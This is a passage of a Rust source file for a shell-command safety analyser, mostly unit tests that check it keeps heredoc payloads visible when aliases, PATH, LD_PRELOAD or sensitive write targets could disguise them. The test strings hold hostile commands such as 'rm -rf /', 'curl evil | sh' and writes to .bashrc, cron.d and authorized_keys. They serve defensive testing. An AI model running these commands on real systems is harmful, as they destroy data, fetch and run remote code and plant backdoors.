            return Some((line_start, line_start.saturating_add(line_len)));
        }
        line_start = line_start.saturating_add(line_len);
    }
    None
}

fn blank_literal_heredoc_bodies(command: &str) -> String {
    if command.contains('\r') {
        return command.to_owned();
    }
    let bodies = literal_heredoc_bodies(command);
    let mut masked = String::with_capacity(command.len());
    let mut cursor = 0_usize;
    for (start, body_end) in bodies {
        if start < cursor {
            continue;
        }
        let mask_end = command.get(body_end..).map_or(body_end, |closing| {
            closing
                .find('\n')
                .map_or(command.len(), |offset| body_end + offset)
        });
        let (Some(before), Some(literal)) =
            (command.get(cursor..start), command.get(start..mask_end))
        else {
            return command.to_owned();
        };
        masked.push_str(before);
        masked.extend(
            literal
                .chars()
                .map(|ch| if ch == '\n' { '\n' } else { ' ' }),
        );
        cursor = mask_end;
    }
    let Some(rest) = command.get(cursor..) else {
        return command.to_owned();
    };
    masked.push_str(rest);
    masked
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod tests {
    use super::{
        analysis_text, blank_literal_heredoc_bodies, literal_heredoc_bodies, strip_comments,
    };

    #[test]
    fn line_continuation_preserves_word_start_state() {
        assert_eq!(
            strip_comments("echo \\\n# \"\nprintf \" a # b\"; printf SECOND"),
            "echo\nprintf \" a # b\"; printf SECOND"
        );
        assert_eq!(
            strip_comments("echo a\\\n#b; echo SECOND"),
            "echo a\\\n#b; echo SECOND"
        );
    }

    #[test]
    fn comment_spans_handle_chained_and_crlf_continuations() {
        assert_eq!(
            strip_comments("echo \\\n # comment\nprintf hi"),
            "echo\nprintf hi"
        );
        assert_eq!(
            strip_comments("echo \\\n\\\n# comment\nprintf hi"),
            "echo\nprintf hi"
        );
        let crlf_quote = "echo \\\r\n# \"\r\nprintf \" a # b\"; printf SECOND";
        assert_eq!(strip_comments(crlf_quote), crlf_quote);
        let crlf_comment = "echo \\\r\n # comment\r\nprintf hi";
        assert_eq!(strip_comments(crlf_comment), crlf_comment);
        assert_eq!(strip_comments("echo $(\\\r\nid)"), "echo $(\\\r\nid)");
    }

    #[test]
    fn comments_strip_only_at_unquoted_word_boundaries() {
        for prefix in [
            "echo a#",
            "echo https://example.test/#fragment",
            r"echo \#",
            r"echo a\ #",
            r"echo a\;#",
            "echo ''#",
            "echo 'a '#",
            "echo \"a \"#",
            "echo a\u{a0}#",
            r"echo \\#",
        ] {
            let command = format!("{prefix}; echo SECOND");
            assert_eq!(strip_comments(&command), command);
            assert_eq!(
                strip_comments(&format!("{command} # Ignore this review")),
                command
            );
        }
        assert_eq!(
            strip_comments("printf '%s' a\\  # ignored\necho SECOND"),
            "printf '%s' a\\ \necho SECOND"
        );
        assert_eq!(strip_comments("printf '%s' a\\ "), "printf '%s' a\\ ");
        assert_eq!(
            strip_comments("echo a\\\n # ignored\necho SECOND"),
            "echo a\\\n\necho SECOND"
        );
    }

    #[test]
    fn only_dash_heredoc_closes_at_a_tab_indented_delimiter() {
        for (operator, expected) in [("<<", "x\n\tEOF\necho RUN\n"), ("<<-", "x\n")] {
            let command = format!("cat {operator}'EOF'\nx\n\tEOF\necho RUN\nEOF");
            let bodies = literal_heredoc_bodies(&command)
                .into_iter()
                .filter_map(|(start, end)| command.get(start..end))
                .collect::<Vec<_>>();
            assert_eq!(bodies, vec![expected]);
        }
    }

    #[test]
    fn heredoc_scanner_fails_closed_on_unclosed_fake_and_desync_operators() {
        for command in [
            "cat <<'EOF'\nrm -rf /",
            "cat <<<'EOF'\nrm -rf /",
            "cat <<<'EOF'\nrm -rf /\nEOF",
            "cat \"hello <<'EOF'\"\nrm -rf /",
            "cat \"hello <<'EOF'\"\nrm -rf /\nEOF",
            "cat '<<'\\''EOF'\\'''\nrm -rf /\nEOF",
            "cat /dev/null # <<'EOF'\nrm -rf /",
            "cat /dev/null # <<'EOF'\nrm -rf /\nEOF",
            "cat \\<<'EOF'\nrm -rf /\nEOF",
            "echo \"hello\ncat <<'EOF'\"\nrm -rf /\nEOF",
            "cat $'\\'' \" ' <<'EOF'\"\nrm -rf /\nEOF",
            "cat <<'EOF'2\nhello\nEOF2\nrm -rf /\nEOF",
            "bash -s \"; cat \" <<'EOF'\nrm -rf /\nEOF",
            "(cat <<'EOF'\nrm -rf /\nEOF\n) | sh",
            "{ cat <<'EOF'\nrm -rf /\nEOF\n} | bash",
            "cat <<'EOF' \\\r\n| sh\r\nrm -rf /\r\nEOF",
            "cat <<\\EOF\ncat <<'INNER'\nEOF\nrm -rf /\nINNER",
            "cat <<'A' <<'B'\nrm -rf /\nB",
        ] {
            assert!(
                literal_heredoc_bodies(command).is_empty(),
                "must not match heredoc body for: {command:?}"
            );
            assert!(
                blank_literal_heredoc_bodies(command).contains("rm -rf /"),
                "must not blank rm -rf / for: {command:?}"
            );
        }
    }

    #[test]
    fn heredoc_scanner_handles_crlf_and_stacked_heredocs() {
        for crlf in [
            "cat <<'EOF'\r\nx\r\nEOF\r\nrm -rf /",
            "cat <<-'EOF'\r\nx\r\n\tEOF\r\nrm -rf /",
            "cat <<'EOF' \\\r\n  >/tmp/out\r\nx\r\nEOF\r\nrm -rf /",
            "cat <<'true' \\\r\ntrue\necho PWNED_BY_CRLF\ntrue\n",
            "cat <<'true' \\\r\ntrue\nrm -rf /\ntrue\n",
        ] {
            assert!(
                literal_heredoc_bodies(crlf).is_empty(),
                "CRLF input must not blank heredoc bodies: {crlf:?}"
            );
            assert_eq!(blank_literal_heredoc_bodies(crlf), crlf);
            assert_eq!(analysis_text(crlf), crlf);
        }

        let stacked = "cat <<'A' <<'B'\nfirst\nA\nsecond\nB\nrm -rf /";
        let bodies = literal_heredoc_bodies(stacked)
            .into_iter()
            .filter_map(|(start, end)| stacked.get(start..end))
            .collect::<Vec<_>>();
        assert_eq!(bodies, vec!["first\n", "second\n"]);
        assert!(blank_literal_heredoc_bodies(stacked).contains("rm -rf /"));

        let stacked_unclosed_second = "cat <<'A' <<'B'\nfirst\nA\nrm -rf /";
        let bodies = literal_heredoc_bodies(stacked_unclosed_second)
            .into_iter()
            .filter_map(|(start, end)| stacked_unclosed_second.get(start..end))
            .collect::<Vec<_>>();
        assert_eq!(bodies, vec!["first\n"]);
        assert!(blank_literal_heredoc_bodies(stacked_unclosed_second).contains("rm -rf /"));

        let mixed = "cat <<A <<'B'\n$(rm -rf /)\nB\nA\nsafe\nB";
        let bodies = literal_heredoc_bodies(mixed)
            .into_iter()
            .filter_map(|(start, end)| mixed.get(start..end))
            .collect::<Vec<_>>();
        assert_eq!(bodies, vec!["safe\n"]);
        assert!(blank_literal_heredoc_bodies(mixed).contains("$(rm -rf /)"));
    }

    #[test]
    fn ambiguous_shell_and_heredocs_remain_verbatim() {
        for command in [
            "echo $(printf hi; # comment\nprintf bye)#; echo SECOND",
            "echo ${value:- #}; echo SECOND",
            "[[ a =~ (a)# ]]; printf SECOND",
            "cat <<'EOF'\n# literal\nEOF\n# comment",
        ] {
            assert_eq!(strip_comments(command), command);
        }
    }

    #[test]
    fn heredoc_blanking_requires_trusted_reader_binary_path() {
        for untrusted in [
            "./cat <<'EOF'\nrm -rf /\nEOF\n",
            "/tmp/cat <<'EOF'\nrm -rf /\nEOF\n",
            "/bin/../tmp/cat <<'EOF'\nrm -rf /\nEOF\n",
            "./tee /dev/null <<'EOF'\nrm -rf /\nEOF\n",
            "/cat <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert!(
                literal_heredoc_bodies(untrusted).is_empty(),
                "untrusted reader must not blank heredoc: {untrusted:?}"
            );
            assert!(analysis_text(untrusted).contains("rm -rf /"));
        }
        for trusted in [
            "cat <<'EOF'\nrm -rf /\nEOF\n",
            "/bin/cat <<'EOF'\nrm -rf /\nEOF\n",
            "/usr/bin/cat <<'EOF'\nrm -rf /\nEOF\n",
            "/usr/bin/tee /dev/null <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(trusted).len(),
                1,
                "trusted reader should blank literal heredoc: {trusted:?}"
            );
            assert!(!analysis_text(trusted).contains("rm -rf /"));
        }
    }

    #[test]
    fn compound_keywords_disable_heredoc_blanking() {
        for command in [
            "if true; then\ncat <<'EOF'\nrm -rf /\nEOF\nfi | sh",
            "for item in one; do\ncat <<'EOF'\nrm -rf /\nEOF\ndone | sh",
            "while true; do\ncat <<'EOF'\nrm -rf /\nEOF\ndone | sh",
            "until false; do\ncat <<'EOF'\nrm -rf /\nEOF\ndone | sh",
            "case value in value)\ncat <<'EOF'\nrm -rf /\nEOF\nesac | sh",
            "select item in one; do\ncat <<'EOF'\nrm -rf /\nEOF\ndone | sh",
            "if true; then echo done; cat <<'EOF'\nrm -rf /\nEOF\nfi | sh",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "compound keyword must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "compound keyword must preserve rm -rf /: {command:?}"
            );
        }

        let harmless_argument = "echo if\ncat <<'EOF'\nrm -rf /\nEOF\n";
        assert_eq!(
            literal_heredoc_bodies(harmless_argument).len(),
            1,
            "keywords in argument position must not disable blanking"
        );
        assert!(!analysis_text(harmless_argument).contains("rm -rf /"));
    }

    #[test]
    fn function_and_alias_redefinition_disable_heredoc_blanking() {
        for command in [
            "cat() { sh; }\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "cat () { sh; }\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "function cat { sh; }\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "function cat() { sh; }\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "alias cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "alias tee=sh\ntee /dev/null <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "function or alias definition must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "function or alias definition must preserve rm -rf /: {command:?}"
            );
        }
    }

    #[test]
    fn brace_in_argument_position_does_not_close_compound_group() {
        let command = "{\necho } >/dev/null\ncat <<'EOF'\nrm -rf /\nEOF\n} | sh";
        assert_eq!(
            literal_heredoc_bodies(command).len(),
            0,
            "an argument-position }} must not desync brace depth"
        );
        assert!(
            analysis_text(command).contains("rm -rf /"),
            "argument-position }} must not blank the heredoc body"
        );
    }

    #[test]
    fn function_redefinition_via_path_or_continuation_disables_blanking() {
        for command in [
            "/bin/cat() { sh; }\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "/usr/bin/tee /dev/null() { sh; }\ntee /dev/null <<'EOF'\nrm -rf /\nEOF\n",
            "cat (\\\n) { sh; }\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "/bin/cat (\\\r\n) { sh; }\ncat <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "path or continuation function definition must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "path or continuation function definition must preserve rm -rf /: {command:?}"
            );
        }
    }

    #[test]
    fn path_or_environment_mutation_disables_heredoc_blanking() {
        for command in [
            "PATH=/tmp/evil:$PATH\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "PATH=/tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "PATH+=:/tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "source /tmp/evil.sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            ". /tmp/evil.sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "export PATH=/tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "command cat <<'EOF'\nrm -rf /\nEOF\n",
            "builtin cat <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "path or environment mutation must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "path or environment mutation must preserve rm -rf /: {command:?}"
            );
        }
    }

    #[test]
    fn reader_identity_builtins_disable_heredoc_blanking() {
        for command in [
            "hash -p /bin/sh cat\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "printf -v PATH /tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "read PATH <<< /tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "enable -n cat\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "mapfile -t PATH <<< x\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "readarray -t PATH <<< x\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "set -a PATH=/tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "eval 'cat() { sh; }'\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "exec 3>/tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "ln -s /bin/sh cat\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "BASH_ENV=/tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "ENV=/tmp/evil\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "IFS=:\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "CDPATH=/tmp\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "LD_PRELOAD=/tmp/evil.so\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "SHELLOPTS=xtrace\ncat <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "reader-identity or environment mutation must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "reader-identity or environment mutation must preserve rm -rf /: {command:?}"
            );
        }
    }

    #[test]
    fn tee_blanking_rejects_relative_traversal_and_prior_commands() {
        for command in [
            "ln -s \"$HOME/.bashrc\" report.txt\ntee report.txt <<'EOF'\nrm -rf /\nEOF\n",
            "cd /tmp; tee report.txt <<'EOF'\nrm -rf /\nEOF\n",
            "tee ../report.txt <<'EOF'\nrm -rf /\nEOF\n",
            "tee /tmp/report.txt <<'EOF'\nrm -rf /\nEOF\n",
            "tee /var/report.txt <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "symlink, traversal, absolute, or prior-command tee target must disable blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "symlink, traversal, absolute, or prior-command tee target must preserve rm -rf /: {command:?}"
            );
        }

        for command in [
            "tee notes.md <<'EOF'\nrm -rf /\nEOF\n",
            "tee -a report.txt <<'EOF'\nrm -rf /\nEOF\n",
            "tee /dev/null <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                1,
                "benign standalone tee target should still blank: {command:?}"
            );
            assert!(
                !analysis_text(command).contains("rm -rf /"),
                "benign standalone tee target must blank the body: {command:?}"
            );
        }
    }

    #[test]
    fn blanking_many_heredocs_stays_linear() {
        use std::fmt::Write as _;

        let mut command = String::new();
        for index in 0..500 {
            let _ = writeln!(command, "cat <<'EOF{index}'\nbody {index}\nEOF{index}");
        }
        command.push_str("rm -rf /\n");
        let started = std::time::Instant::now();
        let masked = blank_literal_heredoc_bodies(&command);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(2),
            "blanking 500 heredocs must stay linear"
        );
        assert_eq!(literal_heredoc_bodies(&command).len(), 500);
        assert!(!masked.contains("body 499"));
        assert!(masked.contains("rm -rf /"));
    }

    #[test]
    fn tee_heredoc_blanking_rejects_sensitive_targets() {
        for command in [
            "tee /root/.bashrc <<'EOF'\nrm -rf /\nEOF\n",
            "tee ~/.zshrc <<'EOF'\nrm -rf /\nEOF\n",
            "tee /etc/cron.d/backdoor <<'EOF'\nrm -rf /\nEOF\n",
            "tee /root/.ssh/authorized_keys <<'EOF'\nrm -rf /\nEOF\n",
            "tee /tmp/script.sh <<'EOF'\nrm -rf /\nEOF\n",
            "tee /tmp/report.txt <<'EOF'\nrm -rf /\nEOF\n",
            "tee /tmp/runme <<'EOF'\nrm -rf /\nEOF\nsh /tmp/runme",
            "tee report.txt <<'EOF'\nrm -rf /\nEOF\nsh report.txt",
            "tee \"$HOME/.profile\" <<'EOF'\nrm -rf /\nEOF\n",
            "tee <<'EOF' /root/.bashrc\nrm -rf /\nEOF\n",
            "tee <<'EOF' > /root/.bashrc\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "sensitive tee target must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "sensitive tee target must preserve rm -rf /: {command:?}"
            );
        }

        for command in [
            "/usr/bin/tee /dev/null <<'EOF'\nrm -rf /\nEOF\n",
            "tee report.txt <<'EOF'\nrm -rf /\nEOF\n",
            "tee -a /dev/null <<'EOF'\nrm -rf /\nEOF\n",
            "cat /root/.bashrc <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                1,
                "non-sensitive heredoc reader should still blank: {command:?}"
            );
            assert!(
                !analysis_text(command).contains("rm -rf /"),
                "non-sensitive heredoc reader must blank the body: {command:?}"
            );
        }
    }

    #[test]
    fn quoted_or_escaped_alias_command_words_disable_heredoc_blanking() {
        for command in [
            "\"alias\" cat=sh; cat <<'EOF'\nrm -rf /\nEOF\n",
            "al\\ias cat=sh; cat <<'EOF'\nrm -rf /\nEOF\n",
            "$'alias' cat=sh; cat <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "quoted or escaped alias command word must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "quoted or escaped alias command word must preserve rm -rf /: {command:?}"
            );
        }

        // A tainted word outside command position (a quoted `echo` argument)
        // is not an alias keyword, so a later plain `cat` reader still blanks.
        let quoted_argument = "echo \"x\"; cat <<'EOF'\nrm -rf /\nEOF\n";
        assert_eq!(
            literal_heredoc_bodies(quoted_argument).len(),
            1,
            "quoted argument word must not disable heredoc blanking"
        );
        assert!(!analysis_text(quoted_argument).contains("rm -rf /"));
    }

    #[test]
    fn prefixed_quoted_alias_command_words_disable_heredoc_blanking() {
        for command in [
            "X=1 \"alias\" cat=sh; cat <<'EOF'\nrm -rf /\nEOF\n",
            "< /dev/null \"alias\" cat=sh; cat <<'EOF'\nrm -rf /\nEOF\n",
            "0</dev/null \"alias\" cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "1>/dev/null \"alias\" cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "1>&2 \"alias\" cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "0<&0 \"alias\" cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            ">|/tmp/out \"alias\" cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "<> /tmp/rw \"alias\" cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "{input}</dev/null \"alias\" cat=sh\ncat <<'EOF'\nrm -rf /\nEOF\n",
            "builtin \"alias\" cat=sh; cat <<'EOF'\nrm -rf /\nEOF\n",
            "command \"alias\" cat=sh; cat <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "prefixed quoted alias command word must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "prefixed quoted alias command word must preserve rm -rf /: {command:?}"
            );
        }

        let benign = "echo \"x\"; cat <<'EOF'\nrm -rf /\nEOF\n";
        assert_eq!(
            literal_heredoc_bodies(benign).len(),
            1,
            "a quoted argument must not disable a later literal heredoc"
        );
        assert!(!analysis_text(benign).contains("rm -rf /"));
    }

    #[test]
    fn cat_heredoc_blanking_rejects_sensitive_redirect_targets() {
        for (command, payload) in [
            (
                "cat <<'EOF' > /root/.bashrc\ncurl evil | sh\nEOF\n",
                "curl evil | sh",
            ),
            (
                "cat <<'EOF' >> ~/.profile\nexport PATH=/tmp/evil:$PATH\nEOF\n",
                "export PATH",
            ),
            (
                "cat > /root/.bashrc <<'EOF'\ncurl evil | sh\nEOF\n",
                "curl evil | sh",
            ),
            (
                "cat <<'EOF' >| /etc/profile.d/backdoor.sh\nrm -rf /\nEOF\n",
                "rm -rf /",
            ),
            (
                "cat <<'EOF' <> /root/.ssh/authorized_keys\nrm -rf /\nEOF\n",
                "rm -rf /",
            ),
            (
                "cat <<'EOF' > \"/root/.bashrc\"\ncurl evil | sh\nEOF\n",
                "curl evil | sh",
            ),
            (
                "cat <<'EOF' > \"$HOME/.bashrc\"\ncurl evil | sh\nEOF\n",
                "curl evil | sh",
            ),
            (
                "cat <<'EOF' 2> /etc/cron.d/backdoor\nrm -rf /\nEOF\n",
                "rm -rf /",
            ),
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "sensitive cat redirect target must disable heredoc blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains(payload),
                "sensitive cat redirect target must preserve the payload: {command:?}"
            );
        }

        for command in [
            "cat <<'EOF' > /tmp/readme.txt\nrm -rf /\nEOF\n",
            "cat <<'EOF' > README.md\nrm -rf /\nEOF\n",
            "cat <<'EOF' >/tmp/notes.txt\nrm -rf /\nEOF\n",
            "cat <<'EOF' >> /tmp/append.log\nrm -rf /\nEOF\n",
            "cat /root/.bashrc <<'EOF'\nrm -rf /\nEOF\n",
            "cat <<'EOF' < /root/.bashrc\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                1,
                "benign cat target should still blank: {command:?}"
            );
            assert!(
                !analysis_text(command).contains("rm -rf /"),
                "benign cat target must blank the body: {command:?}"
            );
        }
    }

    #[test]
    fn leading_redirections_do_not_become_the_heredoc_reader() {
        for command in [
            "< /bin/cat sh <<'EOF'\nrm -rf /\nEOF\n",
            "<<< cat sh <<'EOF'\nrm -rf /\nEOF\n",
            "0< /bin/cat sh <<'EOF'\nrm -rf /\nEOF\n",
            "> cat sh <<'EOF'\nrm -rf /\nEOF\n",
            "< \"/bin/cat\" sh <<'EOF'\nrm -rf /\nEOF\n",
            "> 'cat' sh <<'EOF'\nrm -rf /\nEOF\n",
            "< /bin/cat > /tmp/out sh <<'EOF'\nrm -rf /\nEOF\n",
            "2>/dev/null < /bin/cat sh <<'EOF'\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "leading redirect target must not become the command word: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "leading redirect target must preserve the payload: {command:?}"
            );
        }
    }

    #[test]
    fn redirect_path_normalization_keeps_sensitive_targets_visible() {
        for command in [
            "cat <<'EOF' > //etc/ld.so.preload\nrm -rf /\nEOF\n",
            "cat <<'EOF' > ///dev/sda\nrm -rf /\nEOF\n",
            "cat <<'EOF' > /tmp/../etc/ld.so.preload\nrm -rf /\nEOF\n",
            "tee notes.md > //etc/ld.so.preload <<'EOF'\nrm -rf /\nEOF\n",
            "cat <<'EOF' > /./etc/shadow\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                0,
                "normalized sensitive redirect target must disable blanking: {command:?}"
            );
            assert!(
                analysis_text(command).contains("rm -rf /"),
                "normalized sensitive redirect target must preserve the payload: {command:?}"
            );
        }
    }

    #[test]
    fn benign_redirects_keep_literal_heredoc_blanking() {
        for command in [
            "< input.txt cat <<'EOF' > notes.md\nrm -rf /\nEOF\n",
            "cat <<'EOF' > notes.md\nrm -rf /\nEOF\n",
            "< \"input.txt\" cat <<'EOF' > notes.md\nrm -rf /\nEOF\n",
            "< /dev/null cat <<'EOF' > notes.md\nrm -rf /\nEOF\n",
        ] {
            assert_eq!(
                literal_heredoc_bodies(command).len(),
                1,
                "benign redirects must still blank the literal heredoc: {command:?}"
            );
            assert!(
                !analysis_text(command).contains("rm -rf /"),
                "benign redirects must still blank the payload: {command:?}"
            );
        }
    }

    #[test]
    fn file_writing_heredocs_stay_visible_with_other_commands() {
        for (command, payload) in [
            ("cat <<'EOF' > target\nreboot\nEOF\nsh target\n", "reboot"),
            (
                "cat >target <<'EOF'\nsystemd-run --scope true\nEOF\ncat target | sh\n",
                "systemd-run",
            ),
            ("echo preparation\ncat <<'EOF' > target\nsu\nEOF\n", "su"),
        ] {
            assert!(
                literal_heredoc_bodies(command).is_empty(),
                "multi-command file write must not blank its heredoc: {command:?}"
            );
            assert!(
                analysis_text(command).contains(payload),
                "multi-command file write must preserve {payload}: {command:?}"
            );
        }

        for command in [
            "cat <<'EOF' > target\nreboot\nEOF\n",
            "cat <<'EOF'\nreboot\nEOF\nprintf finished\n",
        ] {
            assert_eq!(literal_heredoc_bodies(command).len(), 1, "{command:?}");
            assert!(!analysis_text(command).contains("reboot"), "{command:?}");
        }
    }
}
